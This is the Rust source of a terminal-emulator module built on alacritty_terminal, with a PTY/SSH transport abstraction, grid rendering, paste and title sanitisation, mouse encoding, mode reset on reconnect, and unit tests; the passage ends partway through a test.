//! Terminal: a program's byte stream (a local shell on a PTY, later an SSH channel) parsed by `alacritty_terminal`
//! and exposed as a plain cell grid a UI can paint.
//!
//! `Terminal` is not `Send`: own it on the UI thread and call `pump` or `snapshot` from a timer; the transport's
//! reader thread only queues `PtyEvent`s on a channel.

use std::cell::RefCell;
use std::io;
use std::rc::Rc;
use std::sync::mpsc::{Receiver, sync_channel};
use std::time::{Duration, Instant};

use alacritty_terminal::event::{Event, EventListener};
use alacritty_terminal::grid::{Dimensions, Scroll};
use alacritty_terminal::index::{Column, Line, Point, Side};
use alacritty_terminal::selection::{Selection, SelectionType};
use alacritty_terminal::term::cell::Flags;
use alacritty_terminal::term::{Config, Osc52, Term, TermMode};
use alacritty_terminal::vte::ansi::{Color, NamedColor, Processor};

use crate::pty::{LocalPty, default_shell};
use crate::theme::Rgba;

/// Output chunks a transport's reader side may queue ahead of `pump`. A full queue holds the reader, so a flood waits
/// at its source (the program's pseudo-terminal, the server's SSH window) instead of piling up in memory faster than
/// `pump` parses it.
pub const OUTPUT_QUEUE: usize = 64;

/// What a transport's reader side reports.
pub enum PtyEvent {
    Data(Vec<u8>),
    /// The program exited, with its exit code; `None` when it could not be read.
    Exit(Option<i32>),
    /// The connection dropped (e.g. an SSH keepalive timeout); the reason is shown to the user. A local PTY never
    /// sends it.
    Lost(String),
}

/// The write side of whatever carries the terminal's bytes: a local PTY or a remote channel.
pub trait Transport {
    fn write(&mut self, bytes: &[u8]) -> io::Result<()>;
    fn resize(&mut self, cols: u16, rows: u16) -> io::Result<()>;
    /// Ends the session (kills the local program, closes the channel).
    fn close(&mut self) -> io::Result<()>;
}

/// One painted cell. Wide characters occupy two cells: the first has `wide`, the second `spacer`.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct GridCell {
    pub ch: char,
    pub fg: Rgba,
    pub bg: Rgba,
    pub bold: bool,
    pub italic: bool,
    pub underline: bool,
    pub wide: bool,
    pub spacer: bool,
    /// Zero-width characters drawn over `ch` (combining accents, e.g. a decomposed Vietnamese "ệ"), in input order.
    pub zerowidth: Vec<char>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct CursorPos {
    pub row: usize,
    pub col: usize,
}

/// Selected cells, `start` to `end` inclusive in reading order.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct GridSelection {
    pub start: CursorPos,
    pub end: CursorPos,
}

#[derive(Clone, Debug)]
pub struct Grid {
    pub cols: usize,
    pub rows: usize,
    /// Row-major, `rows * cols` cells.
    pub cells: Vec<GridCell>,
    /// `None` while the program hides the cursor.
    pub cursor: Option<CursorPos>,
    pub selection: Option<GridSelection>,
}

impl Grid {
    pub fn cell(&self, row: usize, col: usize) -> &GridCell {
        &self.cells[row * self.cols + col]
    }

    pub fn row_text(&self, row: usize) -> String {
        let mut s: String = (0..self.cols)
            .map(|c| self.cell(row, c))
            .filter(|c| !c.spacer)
            .flat_map(|c| std::iter::once(c.ch).chain(c.zerowidth.iter().copied()))
            .collect();
        s.truncate(s.trim_end().len());
        s
    }

    pub fn text(&self) -> String {
        (0..self.rows).map(|r| self.row_text(r)).collect::<Vec<_>>().join("\n")
    }
}

/// Default colors and the 256-color palette (VS Code's dark terminal ANSI colors, xterm cube and ramp).
#[derive(Clone)]
pub struct TermColors {
    pub fg: Rgba,
    pub bg: Rgba,
    palette: [Rgba; 256],
}

impl Default for TermColors {
    fn default() -> Self {
        const ANSI: [u32; 16] = [
            0x000000, 0xcd3131, 0x0dbc79, 0xe5e510, 0x2472c8, 0xbc3fbc, 0x11a8cd, 0xe5e5e5, 0x666666, 0xf14c4c, 0x23d18b, 0xf5f543, 0x3b8eea, 0xd670d6, 0x29b8db, 0xe5e5e5,
        ];
        let mut palette = [Rgba::rgb(0); 256];
        for (i, hex) in ANSI.iter().enumerate() {
            palette[i] = Rgba::rgb(*hex);
        }
        let level = |n: usize| if n == 0 { 0 } else { (55 + 40 * n) as u8 };
        for i in 16..232 {
            let n = i - 16;
            palette[i] = Rgba { r: level(n / 36), g: level(n / 6 % 6), b: level(n % 6), a: 255 };
        }
        for i in 232..256 {
            let v = (8 + 10 * (i - 232)) as u8;
            palette[i] = Rgba { r: v, g: v, b: v, a: 255 };
        }
        TermColors { fg: Rgba::rgb(0xcccccc), bg: Rgba::rgb(0x1e1e1e), palette }
    }
}

impl TermColors {
    fn resolve(&self, color: Color, default: Rgba) -> Rgba {
        match color {
            Color::Named(name) => {
                let name = if (NamedColor::DimBlack..=NamedColor::DimWhite).contains(&name) { name.to_bright() } else { name };
                // The 16 ANSI names index the palette; foreground, background and cursor sit past it (256+).
                self.palette.get(name as usize).copied().unwrap_or(default)
            }
            Color::Indexed(i) => self.palette[i as usize],
            Color::Spec(rgb) => Rgba { r: rgb.r, g: rgb.g, b: rgb.b, a: 255 },
        }
    }
}

/// SGR 2 (faint) text, darkened by the factor Alacritty uses.
fn dim(c: Rgba) -> Rgba {
    let f = |v: u8| (v as f32 * 0.66) as u8;
    Rgba { r: f(c.r), g: f(c.g), b: f(c.b), a: c.a }
}

/// Grid size handed to `alacritty_terminal`, never below 2x1 (a zero-sized grid panics inside the engine).
struct Size {
    cols: usize,
    rows: usize,
}

impl Size {
    fn new(cols: u16, rows: u16) -> Size {
        Size { cols: cols.max(2) as usize, rows: rows.max(1) as usize }
    }
}

impl Dimensions for Size {
    fn total_lines(&self) -> usize {
        self.rows
    }

    fn screen_lines(&self) -> usize {
        self.rows
    }

    fn columns(&self) -> usize {
        self.cols
    }
}

/// Output parsed by one `pump` call at most, by size and by time: a flood (`yes`, `cat` of a large file) would
/// otherwise keep the UI thread parsing and never let it paint. The rest waits for the next call.
const PUMP_BYTES: usize = 1 << 20;
const PUMP_TIME: Duration = Duration::from_millis(8);
/// Chunks are parsed in slices of this size so the budgets above are checked often enough.
const PUMP_SLICE: usize = 16 * 1024;

/// Lines of scrollback a terminal keeps until `set_scrollback` says otherwise: the engine's own default.
pub const SCROLLBACK_DEFAULT: usize = 10_000;

/// The engine's settings with `scrollback` lines of history. OSC 52 is refused by the engine itself, not merely left
/// unanswered by the listener: letting a remote program read or set the local clipboard is a known attack vector.
fn engine_config(scrollback: usize) -> Config {
    Config { osc52: Osc52::Disabled, scrolling_history: scrollback, ..Config::default() }
}

/// Puts back every mode a dead session may have left set: the alternate screen (the primary screen and its
/// scrollback come back), mouse and focus reporting, bracketed paste, application cursor keys and keypad, origin and
/// insert modes, line wrap, alternate scroll, the scroll region (the cursor is saved around it because resetting the
/// region homes the cursor), the G0 charset, a hidden or reshaped cursor and the current colors.
const RESET_MODES: &[u8] = b"\x1b[?1049l\x1b[?1000l\x1b[?1002l\x1b[?1003l\x1b[?1004l\x1b[?1005l\x1b[?1006l\x1b[?2004l\x1b[?1l\x1b>\x1b[?6l\x1b[4l\x1b[?7h\x1b[?1007h\x1b7\x1b[r\x1b8\x1b(B\x0f\x1b[?25h\x1b[0 q\x1b[0m";

pub struct Terminal {
    term: Term<Replies>,
    parser: Processor,
    replies: Replies,
    transport: Box<dyn Transport>,
    rx: Receiver<PtyEvent>,
    /// Output received but not parsed yet (`pump` ran out of budget mid-chunk); parsing resumes at `pending_at`.
    pending: Vec<u8>,
    pending_at: usize,
    /// Time budget of one `pump`; a field only so a test can exhaust it up front.
    pump_time: Duration,
    /// Lines of history the engine keeps.
    scrollback: usize,
    exit: Option<Option<i32>>,
    lost: Option<String>,
    colors: TermColors,
}

impl Terminal {
    /// Starts the user's shell (see `pty::default_shell`) on a local pseudo-terminal.
    pub fn spawn_local(cols: u16, rows: u16) -> io::Result<Terminal> {
        let size = Size::new(cols, rows);
        let (cols, rows) = (size.cols as u16, size.rows as u16);
        let (tx, rx) = sync_channel(OUTPUT_QUEUE);
        let pty = LocalPty::spawn(default_shell(), cols, rows, tx)?;
        Ok(Terminal::with_transport(Box::new(pty), rx, cols, rows))
    }

    /// A terminal over any transport; `rx` carries what the transport's reader side receives.
    pub fn with_transport(transport: Box<dyn Transport>, rx: Receiver<PtyEvent>, cols: u16, rows: u16) -> Terminal {
        let replies = Replies::default();
        let term = Term::new(engine_config(SCROLLBACK_DEFAULT), &Size::new(cols, rows), replies.clone());
        Terminal {
            term,
            parser: Processor::new(),
            replies,
            transport,
            rx,
            pending: Vec::new(),
            pending_at: 0,
            pump_time: PUMP_TIME,
            scrollback: SCROLLBACK_DEFAULT,
            exit: None,
            lost: None,
            colors: TermColors::default(),
        }
    }

    /// Moves queued output into the screen and answers the program's queries; true when anything changed. Parses at
    /// most `PUMP_BYTES` / `PUMP_TIME` worth per call, so keep calling it on later ticks while it returns true. Every
    /// call that finds output parses at least one slice, whatever the clock says, and it returns true while output
    /// may still be queued, so a caller looping until false never stops with data pending.
    pub fn pump(&mut self) -> bool {
        let mut changed = false;
        let started = Instant::now();
        let mut parsed = 0;
        loop {
            if self.pending_at >= self.pending.len() {
                match self.rx.try_recv() {
                    Ok(PtyEvent::Data(bytes)) => (self.pending, self.pending_at) = (bytes, 0),
                    Ok(PtyEvent::Exit(code)) => self.exit = Some(code),
                    Ok(PtyEvent::Lost(reason)) => self.lost = Some(reason),
                    Err(_) => break,
                }
                changed = true;
                continue;
            }
            let end = (self.pending_at + PUMP_SLICE).min(self.pending.len());
            self.parser.advance(&mut self.term, &self.pending[self.pending_at..end]);
            parsed += end - self.pending_at;
            self.pending_at = end;
            changed = true;
            if parsed >= PUMP_BYTES || started.elapsed() >= self.pump_time {
                break;
            }
        }
        // A program that opens a synchronized update (DEC 2026) and never closes it would freeze the screen; the
        // parser only buffers, so the deadline has to be enforced here.
        if self.parser.sync_timeout().sync_timeout().is_some_and(|deadline| Instant::now() >= deadline) {
            self.parser.stop_sync(&mut self.term);
            changed = true;
        }
        let replies = std::mem::take(&mut *self.replies.0.borrow_mut());
        if !replies.is_empty() {
            self.send(&replies);
        }
        changed
    }

    pub fn write(&mut self, bytes: &[u8]) {
        self.send(bytes);
    }

    /// Bytes for the program. Dropped while the connection is lost; a failed write is not reported here because
    /// the transport's reader side reports the same failure as `Exit` or `Lost`.
    fn send(&mut self, bytes: &[u8]) {
        if self.lost.is_none() {
            let _ = self.transport.write(bytes);
        }
    }

    pub fn resize(&mut self, cols: u16, rows: u16) {
        let size = Size::new(cols, rows);
        let (cols, rows) = (size.cols as u16, size.rows as u16);
        self.term.resize(size);
        if self.lost.is_none() {
            let _ = self.transport.resize(cols, rows);
        }
    }

    /// `Some(code)` once the program ended (the inner `None` when no code could be read).
    pub fn exit_status(&self) -> Option<Option<i32>> {
        self.exit
    }

    /// The window title the program last set (OSC 0 / 2), `None` before it set one or after it reset it.
    pub fn title(&self) -> Option<String> {
        self.replies.1.borrow().clone()
    }

    /// Ends the session: kills the local program or closes the channel. Its exit arrives through `pump` as usual.
    pub fn close(&mut self) {
        let _ = self.transport.close();
    }

    /// Why the connection dropped, until `replace_transport` swaps in a new one.
    pub fn lost(&self) -> Option<&str> {
        self.lost.as_deref()
    }

    /// Continues the session on a new transport (a reconnect): the screen and scrollback stay, the new transport is
    /// sized to the current grid.
    pub fn replace_transport(&mut self, transport: Box<dyn Transport>, rx: Receiver<PtyEvent>) {
        let _ = self.transport.close();
        // Nothing of the dead session's state may leak into the new one: output it held back in a synchronized
        // update is shown, a half-received escape sequence or UTF-8 character is dropped with the old parser so it
        // cannot swallow the new stream's first bytes, and the modes it set are put back. Its unparsed output goes
        // with its channel.
        self.parser.stop_sync(&mut self.term);
        self.parser = Processor::new();
        self.parser.advance(&mut self.term, RESET_MODES);
        self.pending.clear();
        self.pending_at = 0;
        // Answers to the old program's queries must not reach the new one.
        self.replies.0.borrow_mut().clear();
        self.transport = transport;
        self.rx = rx;
        self.lost = None;
        self.exit = None;
        let _ = self.transport.resize(self.term.columns() as u16, self.term.screen_lines() as u16);
    }

    /// Shows `text` as a dim line of its own; it is drawn locally and never sent to the transport.
    pub fn inject_notice(&mut self, text: &str) {
        let lead = if self.term.grid().cursor.point.column.0 > 0 { "\r\n" } else { "" };
        // The text can come from the remote side (a server's disconnect reason): control characters are removed so it
        // cannot carry escape sequences that retitle the window, switch modes or ask for a reply.
        let text: String = text.chars().filter(|c| !c.is_control()).collect();
        self.parser.advance(&mut self.term, format!("{lead}\x1b[2m{text}\x1b[0m\r\n").as_bytes());
        // Only the program's own queries may be answered; anything the notice text provoked stays local.
        self.replies.0.borrow_mut().clear();
    }

    /// Selects the cells from `start` to `end` inclusive (screen rows), wherever the pointer started.
    pub fn select(&mut self, start: CursorPos, end: CursorPos) {
        let offset = self.display_offset() as i32;
        let point = |p: CursorPos| Point::new(Line(p.row as i32 - offset), Column(p.col));
        let (a, b) = if (start.row, start.col) <= (end.row, end.col) { (start, end) } else { (end, start) };
        let mut selection = Selection::new(SelectionType::Simple, point(a), Side::Left);
        selection.update(point(b), Side::Right);
        self.term.selection = Some(selection);
    }

    /// Scrolls the view `lines` up into the scrollback (negative: back down); `0` jumps to the live screen.
    pub fn scroll_display(&mut self, lines: i32) {
        self.term.scroll_display(if lines == 0 { Scroll::Bottom } else { Scroll::Delta(lines) });
    }

    /// Keeps at most `lines` above the live screen; lowering it drops the oldest lines at once.
    pub fn set_scrollback(&mut self, lines: usize) {
        if self.scrollback != lines {
            self.term.set_options(engine_config(lines));
            self.scrollback = lines;
        }
    }

    /// Lines kept above the live screen.
    pub fn history_size(&self) -> usize {
        self.term.history_size()
    }

    /// How far the view sits above the live screen, in lines.
    pub fn display_offset(&self) -> usize {
        self.term.grid().display_offset()
    }

    pub fn clear_selection(&mut self) {
        self.term.selection = None;
    }

    pub fn selected_text(&self) -> Option<String> {
        self.term.selection_to_string().filter(|s| !s.is_empty())
    }

    /// The input-related modes the running program has switched on.
    pub fn mode(&self) -> InputMode {
        let m = *self.term.mode();
        InputMode {
            bracketed_paste: m.contains(TermMode::BRACKETED_PASTE),
            app_cursor: m.contains(TermMode::APP_CURSOR),
            mouse_click: m.contains(TermMode::MOUSE_REPORT_CLICK),
            mouse_drag: m.contains(TermMode::MOUSE_DRAG),
            mouse_motion: m.contains(TermMode::MOUSE_MOTION),
            sgr_mouse: m.contains(TermMode::SGR_MOUSE),
            alt_screen: m.contains(TermMode::ALT_SCREEN),
            alternate_scroll: m.contains(TermMode::ALTERNATE_SCROLL),
        }
    }

    /// The visible screen. Pumps pending output first.
    pub fn snapshot(&mut self) -> Grid {
        self.pump();
        let (cols, rows) = (self.term.columns(), self.term.screen_lines());
        let content = self.term.renderable_content();
        let mut cells = Vec::with_capacity(cols * rows);
        for indexed in content.display_iter {
            let cell = indexed.cell;
            let (mut fg, mut bg) = (self.colors.resolve(cell.fg, self.colors.fg), self.colors.resolve(cell.bg, self.colors.bg));
            if cell.flags.contains(Flags::DIM) {
                fg = dim(fg);
            }
            if cell.flags.contains(Flags::INVERSE) {
                std::mem::swap(&mut fg, &mut bg);
            }
            cells.push(GridCell {
                ch: cell.c,
                fg,
                bg,
                bold: cell.flags.contains(Flags::BOLD),
                italic: cell.flags.contains(Flags::ITALIC),
                underline: cell.flags.intersects(Flags::ALL_UNDERLINES),
                wide: cell.flags.contains(Flags::WIDE_CHAR),
                spacer: cell.flags.intersects(Flags::WIDE_CHAR_SPACER | Flags::LEADING_WIDE_CHAR_SPACER),
                zerowidth: cell.zerowidth().map(<[char]>::to_vec).unwrap_or_default(),
            });
        }
        // Engine lines count from the top of the live screen (history is negative); grid rows count from the top of
        // the view, which sits `offset` lines up while scrolled back.
        let offset = content.display_offset as i32;
        let last_row = rows as i32 - 1;
        let row_of = |line: Line| line.0 + offset;
        let cursor = content.mode.contains(TermMode::SHOW_CURSOR).then_some(content.cursor.point).and_then(|p| {
            let row = row_of(p.line);
            (0..=last_row).contains(&row).then_some(CursorPos { row: row as usize, col: p.column.0 })
        });
        let selection = content.selection.and_then(|r| {
            let (top, bottom) = (row_of(r.start.line), row_of(r.end.line));
            if bottom < 0 || top > last_row {
                return None;
            }
            let start = if top < 0 { CursorPos { row: 0, col: 0 } } else { CursorPos { row: top as usize, col: r.start.column.0 } };
            let end = if bottom > last_row { CursorPos { row: rows - 1, col: cols - 1 } } else { CursorPos { row: bottom as usize, col: r.end.column.0 } };
            Some(GridSelection { start, end })
        });
        Grid { cols, rows, cells, cursor, selection }
    }

    /// Pumps until `done(grid)` holds or `timeout` passes; returns the last grid either way.
    pub fn wait_for(&mut self, timeout: Duration, mut done: impl FnMut(&Grid) -> bool) -> (bool, Grid) {
        let deadline = Instant::now() + timeout;
        loop {
            let grid = self.snapshot();
            if done(&grid) {
                return (true, grid);
            }
            if Instant::now() >= deadline {
                return (false, grid);
            }
            std::thread::sleep(Duration::from_millis(20));
        }
    }
}

/// Collects the program's query replies (cursor position, device attributes) until `pump` sends them back, and the
/// window title it last set.
#[derive(Clone, Default)]
struct Replies(Rc<RefCell<Vec<u8>>>, Rc<RefCell<Option<String>>>);

/// Longest window title kept, in characters.
const TITLE_MAX: usize = 256;

impl EventListener for Replies {
    fn send_event(&self, event: Event) {
        match event {
            Event::PtyWrite(text) => self.0.borrow_mut().extend_from_slice(text.as_bytes()),
            // Never acted on, should the engine's OSC 52 setting ever be relaxed: letting a remote program read or set
            // the local clipboard is a known attack vector.
            Event::ClipboardStore(..) | Event::ClipboardLoad(..) => {}
            // The title comes from the program (possibly a remote one) and is only displayed: control characters are
            // dropped and the length is capped.
            Event::Title(title) => *self.1.borrow_mut() = Some(title.chars().filter(|c| !c.is_control()).take(TITLE_MAX).collect()),
            Event::ResetTitle => *self.1.borrow_mut() = None,
            // Everything else is not used yet.
            _ => {}
        }
    }
}

/// The modes of the running program that decide how input is encoded for it.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct InputMode {
    pub bracketed_paste: bool,
    pub app_cursor: bool,
    pub mouse_click: bool,
    pub mouse_drag: bool,
    pub mouse_motion: bool,
    pub sgr_mouse: bool,
    pub alt_screen: bool,
    pub alternate_scroll: bool,
}

impl InputMode {
    /// True when the program asked to be told about the mouse.
    pub fn reports_mouse(&self) -> bool {
        self.mouse_click || self.mouse_drag || self.mouse_motion
    }
}

const ESC: char = '\u{1b}';

/// The bytes that deliver pasted `text` to the program. Bracketed: wrapped in the paste markers, with every ESC removed
/// so the text cannot close the bracket early. Otherwise line breaks become Enter (CR) and every other control character
/// except Tab is dropped, so the text cannot inject escape sequences.
pub fn paste_bytes(text: &str, bracketed: bool) -> Vec<u8> {
    if bracketed {
        let body: String = text.chars().filter(|&c| c != ESC).collect();
        return format!("\x1b[200~{body}\x1b[201~").into_bytes();
    }
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\r' => {
                if chars.peek() == Some(&'\n') {
                    chars.next();
                }
                out.push('\r');
            }
            '\n' => out.push('\r'),
            '\t' => out.push('\t'),
            c if (c as u32) < 0x20 => {}
            c => out.push(c),
        }
    }
    out.into_bytes()
}

/// Lines in `text`: a `\r\n` pair is one break, a break at the very end does not start another line; at least 1.
pub fn text_line_count(text: &str) -> usize {
    let normalized = text.replace("\r\n", "\n").replace('\r', "\n");
    let trimmed = normalized.strip_suffix('\n').unwrap_or(&normalized);
    trimmed.split('\n').count()
}

/// True when `text` holds a line break (`\n` or `\r`): pasting it could run commands the user never saw.
pub fn paste_has_line_break(text: &str) -> bool {
    text.contains(['\n', '\r'])
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum MouseAction {
    Press,
    Release,
    Motion,
}

/// Button code of motion with nothing held. The others: 0 left, 1 middle, 2 right, 64 wheel up, 65 wheel down.
pub const NO_BUTTON: u8 = 3;

/// One mouse event at a zero-based cell, with the modifiers held.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct MouseEvent {
    pub action: MouseAction,
    pub button: u8,
    pub col: usize,
    pub row: usize,
    pub shift: bool,
    pub alt: bool,
    pub ctrl: bool,
}

/// The report for `ev`, or `None` when the program did not ask for it, Shift is held (it keeps the mouse for local
/// selection) or the cell cannot be expressed in the legacy encoding.
pub fn encode_mouse(mode: &InputMode, ev: &MouseEvent) -> Option<Vec<u8>> {
    if !mode.reports_mouse() || ev.shift {
        return None;
    }
    match ev.action {
        MouseAction::Release if ev.button >= 64 => return None,
        MouseAction::Motion if ev.button == NO_BUTTON && !mode.mouse_motion => return None,
        MouseAction::Motion if !(mode.mouse_drag || mode.mouse_motion) => return None,
        _ => {}
    }
    let release = ev.action == MouseAction::Release;
    // The legacy encoding has no release button: every release is button 3.
    let base = if release && !mode.sgr_mouse { NO_BUTTON } else { ev.button };
    let cb = base as u32 + 8 * ev.alt as u32 + 16 * ev.ctrl as u32 + 32 * (ev.action == MouseAction::Motion) as u32;
    let (x, y) = (ev.col + 1, ev.row + 1);
    if mode.sgr_mouse {
        return Some(format!("\x1b[<{cb};{x};{y}{}", if release { 'm' } else { 'M' }).into_bytes());
    }
    if x > 223 || y > 223 {
        return None;
    }
    Some(vec![0x1b, b'[', b'M', 32 + cb as u8, 32 + x as u8, 32 + y as u8])
}

/// `n` arrow-key presses (up or down) for a wheel turn over a full-screen program that has no mouse reporting.
pub fn alternate_scroll_bytes(mode: &InputMode, up: bool, n: usize) -> Vec<u8> {
    let key: &[u8] = match (mode.app_cursor, up) {
        (true, true) => b"\x1bOA",
        (true, false) => b"\x1bOB",
        (false, true) => b"\x1b[A",
        (false, false) => b"\x1b[B",
    };
    key.repeat(n)
}

#[cfg(test)]
mod tests {
    use super::*;
    use portable_pty::CommandBuilder;
    use std::sync::mpsc::channel;

    const WAIT: Duration = Duration::from_secs(20);

    /// Runs `script` in the platform's basic shell on a local PTY.
    fn run(script: &str) -> Terminal {
        #[cfg(windows)]
        let cmd = {
            let mut cmd = CommandBuilder::new("cmd.exe");
            cmd.args(["/c", script]);
            cmd
        };
        #[cfg(not(windows))]
        let cmd = {
            let mut cmd = CommandBuilder::new("/bin/sh");
            cmd.args(["-c", script]);
            cmd
        };
        local(cmd)
    }

    fn local(cmd: CommandBuilder) -> Terminal {
        let (tx, rx) = sync_channel(OUTPUT_QUEUE);
        let pty = LocalPty::spawn(cmd, 80, 24, tx).expect("spawn on a local pty");
        Terminal::with_transport(Box::new(pty), rx, 80, 24)
    }

    /// An in-memory transport that records what the terminal sends it.
    #[derive(Clone, Default)]
    struct Wire {
        sent: Rc<RefCell<Vec<u8>>>,
        sizes: Rc<RefCell<Vec<(u16, u16)>>>,
    }

    impl Wire {
        fn sent(&self) -> String {
            String::from_utf8_lossy(&self.sent.borrow()).into_owned()
        }
    }

    impl Transport for Wire {
        fn write(&mut self, bytes: &[u8]) -> io::Result<()> {
            self.sent.borrow_mut().extend_from_slice(bytes);
            Ok(())
        }

        fn resize(&mut self, cols: u16, rows: u16) -> io::Result<()> {
            self.sizes.borrow_mut().push((cols, rows));
            Ok(())
        }

        fn close(&mut self) -> io::Result<()> {
            Ok(())
        }
    }

    #[test]
    fn a_command_run_in_the_shell_shows_its_output_in_the_grid() {
        let mut t = run("echo hi");
        let (ok, grid) = t.wait_for(WAIT, |g| g.text().lines().any(|l| l.trim() == "hi"));
        assert!(ok, "grid never showed `hi`:\n{}", grid.text());
    }

    #[test]
    fn typed_input_reaches_the_shell_and_is_echoed_back() {
        #[cfg(windows)]
        let shell = CommandBuilder::new("cmd.exe");
        #[cfg(not(windows))]
        let shell = CommandBuilder::new("/bin/sh");
        let mut t = local(shell);
        t.write(b"echo typed-text\r");
        let (ok, grid) = t.wait_for(WAIT, |g| g.text().lines().any(|l| l.trim() == "typed-text"));
        assert!(ok, "no echo output:\n{}", grid.text());
    }

    #[test]
    fn selecting_cells_copies_exactly_those_characters() {
        let mut t = run("echo hello world");
        let (ok, grid) = t.wait_for(WAIT, |g| (0..g.rows).any(|r| g.row_text(r) == "hello world"));
        assert!(ok, "no output:\n{}", grid.text());
        let row = (0..grid.rows).find(|r| grid.row_text(*r) == "hello world").unwrap();
        t.select(CursorPos { row, col: 6 }, CursorPos { row, col: 10 });
        assert_eq!(t.selected_text().as_deref(), Some("world"));
        t.clear_selection();
        assert_eq!(t.selected_text(), None);
    }

    #[test]
    fn resize_changes_the_grid_size() {
        let mut t = Terminal::spawn_local(80, 24).expect("start the default shell");
        t.wait_for(WAIT, |g| !g.text().trim().is_empty());
        t.resize(100, 30);
        let g = t.snapshot();
        assert_eq!((g.cols, g.rows), (100, 30));
    }

    #[test]
    fn ansi_colors_from_the_program_reach_the_cells() {
        #[cfg(windows)]
        let mut t = local({
            let mut cmd = CommandBuilder::new("powershell.exe");
            cmd.args(["-NoProfile", "-Command", "Write-Host (\"{0}[31mred{0}[0m\" -f [char]27)"]);
            cmd
        });
        #[cfg(not(windows))]
        let mut t = run("printf '\\033[31mred\\033[0m\\n'");
        let (ok, grid) = t.wait_for(WAIT, |g| (0..g.rows).any(|r| g.row_text(r).starts_with("red")));
        assert!(ok, "no output:\n{}", grid.text());
        let row = (0..grid.rows).find(|r| grid.row_text(*r).starts_with("red")).unwrap();
        assert_eq!(grid.cell(row, 0).fg, TermColors::default().palette[1], "`ESC[31m` text is not palette red");
    }

    #[test]
    fn a_cursor_position_query_is_answered_through_the_transport() {
        let (tx, rx) = channel();
        let wire = Wire::default();
        let mut t = Terminal::with_transport(Box::new(wire.clone()), rx, 80, 24);
        tx.send(PtyEvent::Data(b"\r\nabc\x1b[6n".to_vec())).unwrap();
        t.pump();
        assert_eq!(wire.sent(), "\x1b[2;4R");
    }

    #[test]
    fn a_reconnect_keeps_the_screen_and_sends_new_input_only_to_the_new_transport() {
        let (tx_old, rx_old) = channel();
        let old = Wire::default();
        let mut t = Terminal::with_transport(Box::new(old.clone()), rx_old, 40, 5);
        let printed: String = (0..10).map(|i| format!("line-{i}\r\n")).collect();
        tx_old.send(PtyEvent::Data(printed.into_bytes())).unwrap();
        tx_old.send(PtyEvent::Lost("keepalive timeout".into())).unwrap();
        // Parsing is budgeted per pump, so drain until idle instead of assuming one call reaches the loss.
        while t.pump() {}
        assert_eq!(t.lost(), Some("keepalive timeout"));

        t.write(b"typed-while-down");
        t.inject_notice("connection lost, reconnecting");

        let (tx_new, rx_new) = channel();
        let new = Wire::default();
        t.replace_transport(Box::new(new.clone()), rx_new);
        assert_eq!(t.lost(), None);
        assert_eq!(new.sizes.borrow().last(), Some(&(40, 5)), "new transport not sized to the grid");

        t.inject_notice("reconnected");
        t.write(b"typed-after");
        tx_new.send(PtyEvent::Data(b"remote-after\r\n".to_vec())).unwrap();

        let screen = t.snapshot().text();
        assert!(screen.contains("reconnected") && screen.contains("remote-after"), "screen:\n{screen}");
        t.scroll_display(t.history_size() as i32);
        let top = t.snapshot().text();
        assert!(top.contains("line-0"), "early lines left the scrollback:\n{top}");
        assert!(top.contains("connection lost, reconnecting") || screen.contains("connection lost, reconnecting"));

        assert_eq!(old.sent(), "", "the dead transport received bytes");
        assert_eq!(new.sent(), "typed-after");
    }

    fn wired(cols: u16, rows: u16) -> (Terminal, Wire, std::sync::mpsc::Sender<PtyEvent>) {
        let (tx, rx) = channel();
        let wire = Wire::default();
        (Terminal::with_transport(Box::new(wire.clone()), rx, cols, rows), wire, tx)
    }

    #[test]
    fn scrollback_keeps_only_the_chosen_number_of_lines_and_a_lower_limit_drops_the_oldest() {
        let (mut t, _wire, tx) = wired(40, 5);
        let print = |from: usize, to: usize| (from..to).map(|i| format!("line-{i}\r\n")).collect::<String>().into_bytes();
        tx.send(PtyEvent::Data(print(0, 300))).unwrap();
        while t.pump() {}
        assert!(t.history_size() > 250, "the default keeps everything printed so far");

        t.set_scrollback(100);
        assert_eq!(t.history_size(), 100, "lowering the limit drops the oldest lines at once");
        t.scroll_display(t.history_size() as i32);
        let top = t.snapshot().text();
        assert!(top.contains("line-196") && !top.contains("line-195"), "the oldest 196 lines are gone:\n{top}");

        tx.send(PtyEvent::Data(print(300, 600))).unwrap();
        while t.pump() {}
        assert_eq!(t.history_size(), 100, "new output never grows the history past the limit");
    }

    #[test]
    fn a_reconnect_drops_the_dead_sessions_modes_and_half_received_escape() {
        let (mut t, _old, tx_old) = wired(40, 5);
        // The shell prints, then a full-screen program takes over and the link drops mid-sequence.
        tx_old.send(PtyEvent::Data(b"shell-output\r\n".to_vec())).unwrap();
        tx_old.send(PtyEvent::Data(b"\x1b[?1049hin-vim\x1b[?1000h\x1b[?1002h\x1b[?1006h\x1b[?2004h\x1b[?1h\x1b=\x1b[?25l\x1b[3".to_vec())).unwrap();
        tx_old.send(PtyEvent::Lost("keepalive timeout".into())).unwrap();
        t.pump();
        // Mouse modes replace each other: `?1002h` (drag reporting) is the one left on.
        assert!(t.term.mode().contains(TermMode::ALT_SCREEN | TermMode::MOUSE_DRAG | TermMode::BRACKETED_PASTE));

        let (tx_new, rx_new) = channel();
        let new = Wire::default();
        t.replace_transport(Box::new(new.clone()), rx_new);
        tx_new.send(PtyEvent::Data(b"1mprompt$ ".to_vec())).unwrap();
        let grid = t.snapshot();

        let leftover = TermMode::ALT_SCREEN
            | TermMode::MOUSE_REPORT_CLICK
            | TermMode::MOUSE_DRAG
            | TermMode::SGR_MOUSE
            | TermMode::BRACKETED_PASTE
            | TermMode::APP_CURSOR
            | TermMode::APP_KEYPAD;
        assert!(!t.term.mode().intersects(leftover), "modes of the dead session survived: {:?}", t.term.mode());
        assert!(grid.cursor.is_some(), "the cursor stayed hidden");
        let screen = grid.text();
        assert!(screen.contains("shell-output") && !screen.contains("in-vim"), "not back on the primary screen:\n{screen}");
        // `ESC [3` of the old stream must not combine with `1m` of the new one into a color change.
        assert!(screen.contains("1mprompt$"), "the new stream's first bytes were swallowed:\n{screen}");
        assert_eq!(new.sent(), "", "the new program received replies it never asked for");
    }

    #[test]
    fn a_flood_of_output_is_parsed_across_several_pumps_without_losing_any() {
